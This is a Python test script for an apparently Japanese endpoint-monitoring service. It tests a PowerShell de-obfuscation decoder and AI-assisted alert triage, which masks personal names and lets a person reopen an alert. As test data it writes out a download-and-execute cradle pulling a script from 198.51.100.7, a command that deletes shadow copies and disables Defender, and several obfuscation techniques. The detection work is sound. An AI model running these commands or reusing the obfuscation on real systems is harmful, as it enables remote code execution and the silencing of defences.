r = post(A, f"{APPS}/from", APPS, key=ap.key_of(P_CL))
with SessionLocal() as s:
    made = s.query(Launcher).all()
    check(r.status_code == 303 and len(made) == 1 and (made[0].name, made[0].signer, made[0].title) == ("claude.exe", "Anthropic, PBC", "Claude")
          and made[0].tenant_id == s.get(Agent, agent_ui_id).tenant_id, "set: the program by its file name and its signer, for this organization")
    lid, other_tenant = made[0].id, [t.id for t in s.query(Tenant) if t.id != made[0].tenant_id][0]
    check(ln.all_of(s, other_tenant) == [], "another organization's lists are as they were")
html, named = A.get(APPS).text, apps_tab(A, "named")
check(n_look(html) == 2 and "Claude から起動したもの (3)" in named and NAMED + "1)" in html and f'action="{APPS}/from/{lid}/off"' in named
      and "「Claude」から起動したものを、「確かめたいもの」に出さないようにしました。" in html and gone not in apps_all(A)
      and tab_n(html, "動いているもの") == 6 and "awk.exe" in apps_tab(A, "main"),
      "what Claude started is off the first list now, and still there to see: among all that runs, and under the program's name")
part = named[named.index("Claude から起動したもの (3)"):]
look_part = html[html.index('<div class="progs">'):html.index('<nav class="others"')]
check(all(x in part for x in ("bash.exe", "awk.exe", "Node.js")) and "tool.exe" not in part and "x.exe" not in part
      and "tool.exe" in look_part and "x.exe" in look_part and "awk.exe" not in look_part and '<span class="gc">2 種類</span>' in look_part
      and 'action="%s/apps/stop/ask"' % PC in part,
      "only what is where an administrator alone can put a file is taken off - through bash and through cmd too; Downloads and Temp stay to be looked at; a row taken off can still be stopped")
check(f'action="{APPS}/from/{lid}/off"' not in apps_all(V) and "Claude から起動したもの (3)" in apps_tab(V, "named"), "a viewer sees them, and cannot undo it")
r = post(A, f"{APPS}/from", APPS, key=ap.key_of(P_CL))
with SessionLocal() as s:
    check(s.query(Launcher).count() == 1 and "同じ設定が、すでにあります" in A.get(APPS).text, "set twice: once")
fresh_list(started(P_CL2))
check("Claude から起動したもの (3)" in apps_tab(A, "named"), "an update that moves the program: still the same program")
fresh_list(started(P_CL2, "Somebody Else Ltd."))
html = A.get(APPS).text
check(not under_name(apps_tab(A, "named")) and n_look(html) == 5 and NAMED + "1)" in html, "the same file name signed by somebody else is not that program")
fresh_list([prog(P_CL, "Claude", "Anthropic, PBC"), prog(P_DL, s=1, y=[P_CL]), prog(P_AWK, s=1, y=[P_DL])])
html = A.get(APPS).text
check(not under_name(apps_tab(A, "named")) and n_look(html) == 2, "started through a program in a person's own folder: not taken off")
r = post(B, f"{APPS}/from/{lid}/off", "/pcs")
with SessionLocal() as s:
    check(s.query(Launcher).count() == 1, "another organization cannot undo it")
r = post(A, f"{APPS}/from/{lid}/off", APPS)
check(r.headers["location"] == APPS + "?f=named", "undoing it leads back to the list it was pressed in")
fresh_list(started())
html = A.get(APPS).text
with SessionLocal() as s:
    check(r.status_code == 303 and s.query(Launcher).count() == 0 and n_look(html) == 5 and NAMED not in html and "出さないことにしている起動元はありません" in apps_tab(A, "named"),
          "undone: everything is back among what is to be looked at")
drain()
agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": version_before or "1.0.0"})

# ------------------------------------------------------------------ packed commands, unpacked (app/decode.py)
import base64  # noqa: E402
import gzip  # noqa: E402
import json as jsonlib  # noqa: E402
import types  # noqa: E402
from app import ai, decode  # noqa: E402
from app.models import Analysis  # noqa: E402


def enc16(s):
    return base64.b64encode(s.encode("utf-16-le")).decode()


CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')"
d = decode.unpack(f"powershell.exe -NoP -W Hidden -enc {enc16(CRADLE)}")
check([l.text for l in d.layers] == [CRADLE] and d.layers[0].how == decode.HOW_ENC and not d.unreadable and not d.cut,
      "an -EncodedCommand is put back into the command it holds")
d = decode.unpack("powershell -enc " + enc16("powershell -e " + enc16(CRADLE)))
check([l.depth for l in d.layers] == [1, 2] and d.layers[1].text == CRADLE, "...also one packed inside another")
gz = base64.b64encode(gzip.compress(CRADLE.encode())).decode()
d = decode.unpack(f"powershell -c \"IEX(New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String('{gz}')))\"")
check([(l.how, l.text) for l in d.layers] == [(decode.HOW_ZIP, CRADLE)], "a compressed part is decompressed")
d = decode.unpack("powershell -c & ('i'+'ex') (\"{1}{0}\" -f 'String','Download'); [char]105+[char]101+[char]120; "
                  "Inv`oke-Expr`ession; ('olleh'[-1..-5] -join ''); p^owershell")
check(len(d.layers) == 1 and d.layers[0].how == decode.HOW_TIDY
      and "& 'iex' 'DownloadString'; 'iex'; Invoke-Expression; 'hello'; powershell" in d.layers[0].text,
      "a command cut into pieces ('a'+'b', -f, [char], reversed, backticks, carets) is glued together")
half = base64.b64encode(CRADLE.encode()).decode()
d = decode.unpack(f"powershell -c \"iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{half[:40]}'+'{half[40:]}')))\"")
check(d.layers[-1].text == CRADLE, "...and what was glued is unpacked in turn")
xored = base64.b64encode(bytes(b ^ 0x41 for b in CRADLE.encode())).decode()
d = decode.unpack(f"powershell -c \"$b=[Convert]::FromBase64String('{xored}');$b|%{{$_ -bxor 0x41}}\"")
check([(l.how, l.text) for l in d.layers] == [(decode.HOW_XOR, CRADLE)], "a part mixed with a number that stands in the command (-bxor) is put back")
d = decode.unpack("powershell -c \"[IO.File]::WriteAllBytes('a.exe',[Convert]::FromBase64String('" + base64.b64encode(b"MZ" + bytes(200)).decode() + "'))\"")
check(len(d.layers) == 1 and d.layers[0].how == decode.HOW_EXE, "a program file inside a command is named as one")
noise = base64.b64encode(bytes(range(130, 250))).decode()
d = decode.unpack(f"powershell -c \"$k=[Convert]::FromBase64String('{noise}')\"")
check(not d.layers and d.unreadable, "what is really encrypted is said to be unreadable, not guessed at")
check(not any(decode.unpack(c).found for c in (
    r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /n "C:\Users\taro\Documents\報告書 2026.docx" /o ""',
    "curl.exe https://example.com/downloads/files/installer/setup/latest/x64/package -o a.exe",
    "certutil -hashfile a.exe SHA256 e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    "node -e somefile.txt", "powershell " + "a" * 9000, "")),
    "an ordinary command, an address, a hash, a long word: nothing is 'unpacked' out of them")
from app import known as KN9, purpose as PU0, quiet as QT9  # noqa: E402
# characters that draw nothing: read back, taken out before a word is looked for, never settled by itself
unseen = lambda t: "".join(chr(0xE0100 + b - 16) if b >= 16 else chr(0xFE00 + b) for b in t.encode())
d = decode.unpack(f"node -e \"eval(dec('{unseen(CRADLE)}'))\"")
check([(l.how, l.text) for l in d.layers] == [(decode.HOW_UNSEEN, CRADLE), (decode.HOW_SEEN, "node -e \"eval(dec(''))\"")] and not d.unreadable,
      "a part written in variation selectors, which shows nothing on a screen, is put back")
hid_bits = "".join("\u3164" if b == "1" else "\uffa0" for c in b"alert('harmless')" for b in f"{c:08b}")
check(decode.unpack(f"x '{hid_bits}'").layers[0].text == "alert('harmless')"
      and decode.unpack("x '" + "".join(chr(0xE0000 + ord(c)) for c in "say nothing of this") + "'").layers[0].text == "say nothing of this",
      "...and one written in two fillers as 0 and 1, and one in tags")
d = decode.unpack("x '" + "".join(chr(0xE0100 + i * 37 % 240) for i in range(60)) + "'")
check(d.unreadable and not any(l.how == decode.HOW_UNSEEN for l in d.layers), "...a long row that says nothing readable is said to be unreadable")
split = "powershell ('vssad\u200bmin del\u200bete shadows /all; Set-Mp\u200bPreference -DisableRealtimeMonitoring 1' -replace [char]0x200b,'')"
check(decode.does({"CommandLine": split}) == ["blind", "destroy"] and not decode.calm({"CommandLine": split})
      and decode.unpack(split).layers[0].how == decode.HOW_SEEN, "a word cut in two by a character that cannot be seen is found all the same")
check(not decode.unpack("cmd /c echo \u2714\ufe0f \U0001F468\u200d\U0001F469 \U0001F3F4\U000E0067\U000E0062\U000E0065\U000E006E\U000E0067\U000E007F").unreadable
      and not decode.unpack("cmd /c echo \u2714\ufe0f \U0001F468\u200d\U0001F469").found, "an emoji is not something hidden")
hid_file = {"Image": r"C:\Users\a\AppData\Local\Programs\Microsoft VS Code\Code.exe", "Signer": "Microsoft Corporation",
            "TargetFilename": r"C:\Users\a\.vscode\extensions\x.y-1.0.0\extension.js", "Hidden": "long", "HiddenRun": "900", "RunsText": "yes"}
check(PU0.risky(hid_file) and PU0.by_dev_app(hid_file) and decode.hides({"CommandLine": "node -e '" + unseen("x" * 40) + "'"})
      and not decode.hides({"CommandLine": "node a.js"}) and not decode.calm(hid_file),
      "a file with hidden text, written by a development app: a PC used for development does not settle it by itself")
check(KN9.heavy("invisible_code_runs", "medium") and not QT9.can_except("medium", "invisible_code_file") and QT9.can_except("medium", "ps_encoded"),
      "...nor is it settled because it was fine before, nor can the program that wrote it be excepted")
check({"invisible_code_runs", "invisible_code_file", "invisible_code_spread", "invisible_code_command"} <= set(RULE_TEXTS), "the four rules have their sentences")
scr = {"ps_script_defender_disable", "ps_script_shadow_delete", "ps_script_log_clear", "ps_script_credential_dump", "ps_script_amsi_off", "ps_script_download_run"}
check(scr <= set(RULE_TEXTS) and all(KN9.heavy(r, "medium") and not QT9.can_except("medium", r) for r in scr)
      and not KN9.heavy("script_from_download", "medium"),
      "what a script did: six rules with their sentences, none settled because it was fine before, and PowerShell itself cannot be excepted")
long_cmd = "powershell.exe -NoProfile -EncodedCommand " + enc16("Write-Host 'x'; " * 200)
d = decode.unpack(long_cmd[:decode.RECORD_MAX])
check(d.cut and d.layers[0].cut and d.layers[0].text.startswith("Write-Host 'x'; Write-Host 'x';"),
      "a record cut at the PC's limit is unpacked as far as it goes, and says that its end is missing")
t0 = time.time()
bomb = decode.unpack("x FromBase64String('" + base64.b64encode(gzip.compress(b"A" * 20_000_000)).decode() + "')")
decode.unpack("powershell " + "+".join(["'a'"] * 9000))
decode.unpack("(" * 30000 + "'a'" + ")" * 30000)
check(time.time() - t0 < 10 and bomb.cut and all(len(l.text) <= decode.MAX_OUT for l in bomb.layers),
      "a part that grows without end, and a command made to be slow to read, stop at a limit")

# ------------------------------------------------------------------ a notice read by an AI (app/ai.py)
ratelimit._buckets.clear()
AI = TestClient(app)
signup(AI, "ひつじ会", "owner@hitsuji.example", "password-AI1")
with SessionLocal() as s:
    ai_tid = s.query(User).filter(User.email == "owner@hitsuji.example").one().tenant_id
key_ai = TestClient(app).post("/api/v1/enroll", json={"token": make_token(AI), "hostname": "HITSUJI-PC01", "user": "山田"}).json()["agent_key"]
PSH = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
INNER = ("Copy-Item 'C:\\Users\\yamada.taro\\Documents\\名簿.xlsx' \\\\fileserver01\\share; "
         "Send-MailMessage -To owner@hitsuji.example -Subject HITSUJI-PC01 -Body 'ひつじ会 mail.hitsuji.example'; " + CRADLE)


def packed(inner=INNER, rule="ps_encoded_hidden", level="high", **more):
    return alert(rule, "PowerShell hidden encoded command", level, Image=PSH, Signer="Microsoft Windows",
                 CommandLine=f"powershell.exe -NoP -W Hidden -enc {enc16(inner)}",
                 ParentImage="C:\\Users\\yamada.taro\\AppData\\Local\\Temp\\請求書.pdf.exe",
                 User="HITSUJI\\yamada.taro", ProcessId="5120", **more)


def newest_ai_alert():
    with SessionLocal() as s:
        return s.query(Alert.id).filter(Alert.tenant_id == ai_tid).order_by(Alert.id.desc()).first()[0]


def readings(**where):
    with SessionLocal() as s:
        return s.query(Analysis).filter(Analysis.tenant_id == ai_tid).filter_by(**where).order_by(Analysis.id).all()


sent = []           # what would have left this server
answer = {"verdict": "danger", "summary": "PowerShell が、名簿のファイルを別の場所へ写し、インターネットから取ってきた命令を実行します。",
          "reasons": ["文書に見せかけた名前のアプリから起動されています。", "<script>alert(1)</script> 外のアドレスから命令を取ってきます。"],
          "steps": ["このパソコンをネットワークから切り離してください。", "使っている人に、開いたファイルを確かめてください。"], "partial": False}


def fake_call(body):
    sent.append(body)
    if isinstance(answer, Exception):
        raise answer
    return {"data": answer, "model": "claude-test", "tokens_in": 1200, "tokens_out": 300}


real_call, ai.call = ai.call, fake_call
keep_ai = (settings.ai_tenants, settings.ai_per_pc, settings.ai_min, settings.ai_model)
try:
    # --- the operator has not opened it to anybody: nothing is offered, nothing is sent
    settings.ai_tenants = ""
    ingest(key_ai, packed())
    first_id = newest_ai_alert()
    page = AI.get(f"/alerts/{first_id}").text
    check(not sent and not readings() and "AI が読んだ結果" not in page and "AI による分析" not in settings_all(AI)
          and "AI による分析" not in AI.get("/settings?s=ai").text, "where the operator does not offer it, there is no AI anywhere")
    check("隠されていた中身" in visible(page) and "DownloadString(&#39;http://198.51.100.7/a.ps1&#39;)" in page
          and "DownloadString" not in visible(page), "the command unpacked is shown without any AI, in the fold for details")
    r = post(AI, "/settings/ai", "/settings", use="1")
    post(AI, f"/alerts/{first_id}/ai", f"/alerts/{first_id}")
    with SessionLocal() as s:
        check(s.get(Tenant, ai_tid).ai_on == 0 and not sent, "...and it cannot be switched on or asked for by a made-up request")

    # --- offered to this organization, which has not switched it on
    settings.ai_tenants = f"999999, {ai_tid}"
    ingest(key_ai, again(packed()))
    page = AI.get(f"/alerts/{newest_ai_alert()}").text
    check(not sent and "この組織では、AI による分析を使っていません" in page and "AI による分析" in AI.get("/settings?s=ai").text
          and "AI による分析" not in settings_all(A) and "AI が読んだ結果" not in A.get(f"/alerts/{dl_id}").text,
          "offered but not switched on: nothing is sent, the page says how to switch it on; another organization sees nothing of it")
    post(AI, f"/alerts/{first_id}/ai", f"/alerts/{first_id}")
    check(not sent, "...and asking by hand sends nothing either")
    link_av = invite(AI, "viewer@hitsuji.example", "viewer")
    AV, _ = join(link_av, "見るだけの人", "password-AV1")
    post(AV, "/settings/ai", "/settings", use="1")
    with SessionLocal() as s:
        check(s.get(Tenant, ai_tid).ai_on == 0, "a viewer cannot switch it on")
    r = post(AI, "/settings/ai", "/settings", use="1")
    page = AI.get("/settings?s=ai").text
    with SessionLocal() as s:
        check(r.headers["location"] == "/settings?s=ai" and s.get(Tenant, ai_tid).ai_on == 1 and "AI による分析を使っています" in page
              and "月に 30 回まで" in page and "今月は 30 回のうち 0 回を使い、30 回残っています" in page and 'style="width:0%"' in page,
              "a manager switches it on; the page says how many readings a month holds, and shows what is left as a meter")

    # --- a new notice is read by itself, once; names do not leave
    db_set(Alert, (Alert.tenant_id == ai_tid,), status="resolved", resolution="handled", resolved_at=utcnow())
    ingest(key_ai, packed())
    new_id = newest_ai_alert()
    out = jsonlib.dumps(sent, ensure_ascii=False)
    check(len(sent) == 1 and all(w not in out for w in ("yamada", "HITSUJI", "hitsuji", "ひつじ会", "fileserver01", "owner@", enc16(INNER)[:40], "5120"))
          and all(w in out for w in ("user1", "server1", "(メールアドレス)", "(団体名)", "(団体のドメイン)", "198.51.100.7", "DownloadString", "名簿.xlsx", "請求書.pdf.exe"))
          and sent[0]["event"]["CommandLine"] == "powershell.exe -NoP -W Hidden -enc " + ai.PACKED,
          "what is sent has the command unpacked, and no name of a person, a PC, a server, the organization or its mail")
    check(set(sent[0]) == {"rule", "event", "decoded", "unreadable", "times_seen"} and sent[0]["rule"]["id"] == "ps_encoded_hidden"
          and set(sent[0]["event"]) == {"Image", "CommandLine", "Signer", "ParentImage"} and set(sent[0]["rule"]) == {"id", "title", "level", "category", "meaning"},
          "...only the rule and the fields that say what ran; not who was logged on, no id of the organization")
    row = readings()[-1]
    check((row.state, row.verdict, row.charged, row.asked_by, row.alert_id, row.model, row.tokens_in, row.tokens_out)
          == ("done", "danger", "plan", None, new_id, "claude-test", 1200, 300), "the answer is kept, with what it cost and against what it counts")
    page = AI.get(f"/alerts/{new_id}").text
    check("危険な動きの可能性が高いです" in page and "名簿のファイルを別の場所へ写し" in page and "このパソコンをネットワークから切り離してください。" in page
          and "AI は何も操作しません" in page and "AI に読んでもらう" not in page, "the page of the お知らせ shows the verdict, the reasons and what to do")
    check("<script>alert(1)</script>" not in page and "&lt;script&gt;alert(1)&lt;/script&gt;" in page, "what the AI wrote is shown as text, never as part of the page")
    check("AI に送った内容" in page and "AI に送った内容" not in visible(page) and "user1" in page, "what was sent can be read on the page, in the fold for details")
    with SessionLocal() as s:
        check(s.get(Alert, new_id).status == "open", "a verdict settles nothing: the お知らせ is still waiting for a person")
    check("危険な動きの可能性が高いです" in AV.get(f"/alerts/{new_id}").text, "a viewer reads the result too")

    # --- the same content again, and more of the same notice: not sent by itself
    ingest(key_ai, again(packed()), again(packed()))
    check(len(sent) == 1 and len(readings()) == 1, "the same thing again is not read again")
    ingest(key_ai, packed(INNER + "; Remove-Item C:\\Windows\\Temp\\a.ps1"))
    later_id = newest_ai_alert()
    page = AI.get(f"/alerts/{later_id}").text
    check(len(sent) == 1 and "同じお知らせの、前の動きを読んだ結果です" in page and "いちばん新しい動きを AI に読んでもらう" in page and "今月はあと 29 回" in page,
          "a later, different command of the same お知らせ is not sent by itself: the page shows the earlier reading and offers to ask")
    r = post(AV, f"/alerts/{later_id}/ai", f"/alerts/{later_id}")
    r2 = post(A, f"/alerts/{later_id}/ai", "/alerts")
    r3 = AI.post(f"/alerts/{later_id}/ai", data={"csrf": "wrong"}, follow_redirects=False)
    check(len(sent) == 1 and r2.headers["location"] == "/alerts", "a viewer, another organization, a request without the token: nothing is sent")
    r = post(AI, f"/alerts/{later_id}/ai", f"/alerts/{later_id}")
    page = AI.get(f"/alerts/{later_id}").text
    check(r.headers["location"] == f"/alerts/{later_id}#ai" and len(sent) == 2 and sent[1]["times_seen"] == 4 and readings()[-1].asked_by is not None
          and "前の動きを読んだ結果" not in page and "Remove-Item" in jsonlib.dumps(sent[1]), "a manager asks: that one is read")
    post(AI, f"/alerts/{later_id}/ai", f"/alerts/{later_id}")
    check(len(sent) == 2, "asking twice for the same content sends it once")

    # --- another PC of the organization doing the very same thing: the answer is there already
    key_ai2 = TestClient(app).post("/api/v1/enroll", json={"token": make_token(AI), "hostname": "HITSUJI-PC02", "user": "佐藤"}).json()["agent_key"]
    ingest(key_ai2, {**packed(), "host": "HITSUJI-PC02"})
    check(len(sent) == 2 and "危険な動きの可能性が高いです" in AI.get(f"/alerts/{newest_ai_alert()}").text,
          "the same content on another PC is not sent again: the answer that is there is shown")
    with SessionLocal() as s:
        check(ai.find(s, a_tid, readings()[0].key, utcnow()) is None, "...but never an answer that belongs to another organization")

    # --- what is not read by itself: the "Info" kind, and what was settled as it arrived
    ingest(key_ai, packed(CRADLE + " # low", rule="ps_encoded_note", level="low"))
    check(len(sent) == 2, "a record of the 参考 kind is not sent by itself")

    # --- a verdict of "safe" on a rule its authors call serious
    answer = {"verdict": "safe", "summary": "決まった時刻の点検のための命令です。", "reasons": ["署名のあるアプリです。"], "steps": ["何もする必要はありません。"], "partial": True}
    ingest(key_ai, packed("Get-Date", rule="ps_download_exec"))
    safe_id = newest_ai_alert()
    page = AI.get(f"/alerts/{safe_id}").text
    with SessionLocal() as s:
        check(len(sent) == 3 and "問題のない操作に見えます" in page
              and "命令の全部は読めていません" in page and "はっきりした危険は見つからなかったので、対応済みにしました" in page
              and (s.get(Alert, safe_id).status, s.get(Alert, safe_id).resolution) == ("resolved", "ai_unsure"),
              "\"safe\" from a reading that says it could not make out a part: settled, but not as an ordinary operation")

    # --- the month's share, and readings bought on top of it
    settings.ai_per_pc, settings.ai_min = 0, 3
    ingest(key_ai, packed("Get-ChildItem C:\\", rule="lsass_dump_comsvcs"))
    full_id = newest_ai_alert()
    page = AI.get(f"/alerts/{full_id}").text
    check(len(sent) == 3 and "今月 AI に読んでもらえる回数を、使い切りました (月に 3 回)" in page and "AI に読んでもらう</button>" not in page,
          "past the month's share nothing is sent, and the page says so")
    post(AI, f"/alerts/{full_id}/ai", f"/alerts/{full_id}")
    check(len(sent) == 3 and len(readings()) == 3, "...asking by hand included")
    db_set(Tenant, (Tenant.id == ai_tid,), ai_points=2)
    answer = ai.Failed("busy")
    post(AI, f"/alerts/{full_id}/ai", f"/alerts/{full_id}")
    page = AI.get(f"/alerts/{full_id}").text
    row = readings()[-1]
    with SessionLocal() as s:
        check(len(sent) == 4 and (row.state, row.error, row.charged) == ("failed", "busy", "") and s.get(Tenant, ai_tid).ai_points == 2
              and ai.WHY["busy"] in page and "もう一度 AI に読んでもらう" in page and "今月はあと 2 回" in page,
              "a reading that failed costs nothing (a bought one is given back) and can be asked for again")
    answer = {"verdict": "check", "summary": "フォルダの中身を一覧にする命令です。", "reasons": [], "steps": ["使っている人に確かめてください。"], "partial": False}
    post(AI, f"/alerts/{full_id}/ai", f"/alerts/{full_id}")
    row = readings()[-1]
    with SessionLocal() as s:
        check(len(sent) == 5 and (row.state, row.verdict, row.charged) == ("done", "check", "points") and s.get(Tenant, ai_tid).ai_points == 1
              and "使っている人への確認をおすすめします" in AI.get(f"/alerts/{full_id}").text and "追加の回数が 1 回残っています" in AI.get("/settings?s=ai").text,
              "past the month's share a bought reading is used, one for one")

    # --- answers that cannot be used
    db_set(Tenant, (Tenant.id == ai_tid,), ai_points=5)
    for bad, code in ((ai.Failed("refused"), "refused"), ({"verdict": "maybe", "summary": "x"}, "output"),
                      ({"verdict": "safe", "summary": ""}, "output"), (RuntimeError("boom"), "error")):
        answer = bad
        ingest(key_ai, packed(f"Get-Item {code} {len(sent)}", rule=f"ai_bad_{len(sent)}"))
        row = readings()[-1]
        check(row.error == code and row.state == ("refused" if code == "refused" else "failed") and row.charged == ""
              and ai.WHY[code] in AI.get(f"/alerts/{newest_ai_alert()}").text, f"an answer that cannot be used ({code}) is said so, and not counted")
    with SessionLocal() as s:
        check(s.get(Tenant, ai_tid).ai_points == 5, "...and every bought reading is given back")
        s.add(Analysis(tenant_id=ai_tid, agent_id=row.agent_id, alert_id=row.alert_id, rule_id="stale", key="k" * 64, state="pending",
                       charged="points", created_at=utcnow() - dt.timedelta(minutes=ai.PENDING_MIN + 1)))
        s.execute(Tenant.__table__.update().where(Tenant.id == ai_tid).values(ai_points=4))
        s.commit()
    AI.get(f"/alerts/{full_id}")
    stale = readings(rule_id="stale")[0]
    with SessionLocal() as s:
        check((stale.state, stale.error, stale.charged) == ("failed", "stale", "") and s.get(Tenant, ai_tid).ai_points == 5,
              "an asking that never got its answer (the worker went away) is closed and given back")

    # --- "safe" of the whole record is gone by: the notice is dealt with, the PC is 「守られています」 again
    def told(key=None):
        return TestClient(app).post("/api/v1/heartbeat", headers={"Authorization": f"Bearer {key or key_ai}"}, json={}).json()["open_important"]
    def state_of(alert_id):
        with SessionLocal() as s:
            a = s.get(Alert, alert_id)
            return (a.status, a.resolution, a.resolved_by)
    db_set(Alert, (Alert.tenant_id == ai_tid,), status="resolved", resolution="handled", resolved_at=utcnow())
    check(told() == "0", "(nothing is open for this PC)")
    answer = {"verdict": "safe", "summary": "毎朝の点検で、日付を調べるだけの命令です。", "reasons": ["Windows に付いているアプリです。"], "steps": ["何もする必要はありません。"], "partial": False}
    n = len(sent)
    ingest(key_ai, packed("Get-Date -Format o", rule="lsass_dump_procdump"), again(packed("Get-Date -Format o", rule="lsass_dump_procdump")))
    ok_id = newest_ai_alert()
    page = AI.get(f"/alerts/{ok_id}").text
    with SessionLocal() as s:
        rows_ok = s.query(Alert).filter(Alert.tenant_id == ai_tid, Alert.rule_id == "lsass_dump_procdump").all()
        check(len(sent) == n + 1 and len(rows_ok) == 2 and all((a.status, a.resolution, a.resolved_by) == ("resolved", "ai", None) for a in rows_ok)
              and rows_ok[0].resolve_note.startswith("AI の見立て: 毎朝の点検"),
              "an important お知らせ read as \"safe\": dealt with by the reading, by no person, both alerts of it, for one reading")
    check(told() == "0" and "不審な動きあり" not in AI.get("/pcs").text, "...so the PC is told that nothing is open, and the list does not say 「不審な動きあり」")
    check("AI が" in page and "「問題のない操作」と見たので、対応済みにしました。人は確かめていません。" in page and "この見立てに沿って、対応済みにしました" in page
          and "対応待ちに戻す" in page and "AI の見立てで対応済み" in AI.get("/alerts?show=done").text,
          "the page says who settled it (the AI, no person) and offers to put it back; the list of 対応済み marks it")
    ingest(key_ai, again(packed("Get-Date -Format o", rule="lsass_dump_procdump")))
    check(len(sent) == n + 1 and state_of(newest_ai_alert()) == ("resolved", "ai", None) and told() == "0",
          "the very same thing again: the answer that is there holds for it, nothing is sent, and it is not left waiting")
    # a person does not agree: put back, it stays for a person, whatever is read after that
    post(AI, f"/alerts/{ok_id}/reopen", f"/alerts/{ok_id}")
    check(state_of(ok_id)[:2] == ("open", "kept") and told() == "1" and "不審な動きあり" in AI.get("/pcs").text,
          "put back by a person: open again, and the PC and the list say so")
    page = AI.get(f"/alerts/{ok_id}").text
    check("対応済みにしていません (担当の方が対応待ちに戻したためです)" in page, "...and its page says that the reading did not settle it, and why")
    n_kept = len(sent)
    post(AI, f"/alerts/{ok_id}/ai", f"/alerts/{ok_id}")
    check(state_of(ok_id)[:2] == ("open", "kept") and told() == "1", "asked to read it again by hand: still for the person who put it back")
    ingest(key_ai, again(packed("Get-Date -Format o", rule="lsass_dump_procdump")))
    check(len(sent) == n + 1 and state_of(ok_id)[:2] == ("open", "kept") and told() == "1", "more of it arrives: nothing closes what a person put back")
    post(AI, f"/alerts/{ok_id}/resolve", f"/alerts/{ok_id}", resolution="benign")
    check(state_of(ok_id)[0] == "resolved" and state_of(ok_id)[1] == "benign" and told() == "0", "the person settles it: an ordinary 対応済み")
    # ...but not for a notice that is for the console only, however "safe" it reads. A person decides
    with SessionLocal() as s:
        points = s.get(Tenant, ai_tid).ai_points
    ingest(key_ai, {**packed("Get-Date -Format o", rule="console_only_ai"), "private": True})
    only_ai = newest_ai_alert()
    only_page = AI.get(f"/alerts/{only_ai}").text
    check(state_of(only_ai)[:2] == ("open", "") and "この見立てでは対応済みにしていません" in only_page and told() == "0" and "不審な動きあり" in AI.get("/pcs").text,
          "read as \"safe\", a rule for the console only stays open there, says why, and the PC hears nothing of it")
    db_set(Alert, (Alert.id == only_ai,), status="resolved", resolution="handled", resolved_at=utcnow())
    with SessionLocal() as s:
        check(s.get(Tenant, ai_tid).ai_points == points - 1, "(it took one bought reading, which the checks below count on: given back)")
    db_set(Tenant, (Tenant.id == ai_tid,), ai_points=points)
    # other content of the same notice is not closed on that reading: it gets its own
    answer = {"verdict": "safe", "summary": "時刻を調べるだけの命令です。", "reasons": [], "steps": [], "partial": False}
    n = len(sent)
    ingest(key_ai, packed("Get-Date -UFormat %s", rule="lsass_dump_rdrleakdiag"), packed("Get-Date; whoami", rule="lsass_dump_rdrleakdiag"),
           packed("Get-Date -UFormat %s", rule="lsass_dump_rdrleakdiag", ProcessGuid="{again}"))
    with SessionLocal() as s:
        got = [(a.status, a.resolution) for a in s.query(Alert).filter(Alert.tenant_id == ai_tid, Alert.rule_id == "lsass_dump_rdrleakdiag").order_by(Alert.id)]
    check(len(sent) == n + 2 and got == [("resolved", "ai")] * 3 and told() == "0",
          "three alerts of one お知らせ, two different commands: each command is read once, and each alert goes by the reading of its own")
    # what a reading called fine is remembered by its shape (app/known.py): the next one of it is settled with no reading at all
    from app import known as KN0  # noqa: E402
    signed = alert("ps_encoded_hidden", "t", "high", **by_claude(CommandLine="pwsh -NoP -W Hidden -enc " + enc16("Get-Date -Format s")))
    n = len(sent)
    ingest(key_ai, signed)
    first_signed = newest_ai_alert()
    ingest(key_ai, again(signed))
    with SessionLocal() as s:
        a2 = s.get(Alert, newest_ai_alert())
        check(len(sent) == n + 1 and state_of(first_signed)[:2] == ("resolved", "ai")
              and (a2.status, a2.resolution, a2.resolve_note) == ("resolved", KN0.RESOLUTION, KN0.NOTE_OWN_AI) and told() == "0",
              "a signed program's command read as \"safe\": the same shape again is settled as it arrives, by the ledger, and nothing is sent")
    db_set(Alert, (Alert.tenant_id == ai_tid, Alert.rule_id == "ps_encoded_hidden"), status="resolved", resolution="handled", resolved_at=utcnow())
    answer = {"verdict": "check", "summary": "だれが動かしたのか、記録からは分かりません。", "reasons": [], "steps": ["使っている人に確かめてください。"], "partial": False}
    n = len(sent)
    ingest(key_ai, packed("Get-Date; hostname", rule="lsass_dump_rdrleakdiag"))
    unsure_id = newest_ai_alert()
    page = AI.get(f"/alerts/{unsure_id}").text
    check(len(sent) == n + 1 and state_of(unsure_id)[:2] == ("resolved", "ai_unsure") and told() == "0" and "stopped" not in sent[-1]
          and "はっきりした危険は見つからなかったので、対応済みにしました" in page and "この見立てに沿って、対応済みにしました" in page,
          "read as 「確認をおすすめ」: the AI ends that too, and the page says on what ground")
    post(AI, f"/alerts/{unsure_id}/reopen", f"/alerts/{unsure_id}")
    check(state_of(unsure_id)[:2] == ("open", "kept") and told() == "1", "...and a person can put it back, where it stays")
    post(AI, f"/alerts/{unsure_id}/resolve", f"/alerts/{unsure_id}", resolution="handled")
    # dangerous: with a person while it may be running, ended by the AI where the PC had stopped it
    from app import attention as _at0  # noqa: E402
    db_set(Tenant, (Tenant.id == ai_tid,), ai_points=10)
    def heard(alert_id, asked):
        with SessionLocal() as s:
            a = s.get(Alert, alert_id)
            want = _at0.settled_key(a.ts, a.rule_id)
            return [x[0] for x in _at0.settled(s, s.get(Agent, a.agent_id), asked).split() if x[1:17] == want]
    answer = {"verdict": "danger", "summary": "文書から命令が動きました。", "reasons": [], "steps": [], "partial": False}
    n = len(sent)
    stop_ev = packed("whoami /all", rule="office_child_shell")
    ingest(key_ai, stop_ev)
    live_id = newest_ai_alert()
    page = AI.get(f"/alerts/{live_id}").text
    check(len(sent) == n + 1 and state_of(live_id)[:2] == ("open", "") and told() == "1" and heard(live_id, 3) == ["c"]
          and "アプリが動いたままかもしれないので" in page and 'class="blk"' not in page, "dangerous, and nobody stopped it: it waits for a person, who is told why")
    db_set(Alert, (Alert.id == live_id,), status="resolved", resolution="handled", resolved_at=utcnow())
    ingest(key_ai, {**again(stop_ev), "act": 2})
    failed_id = newest_ai_alert()
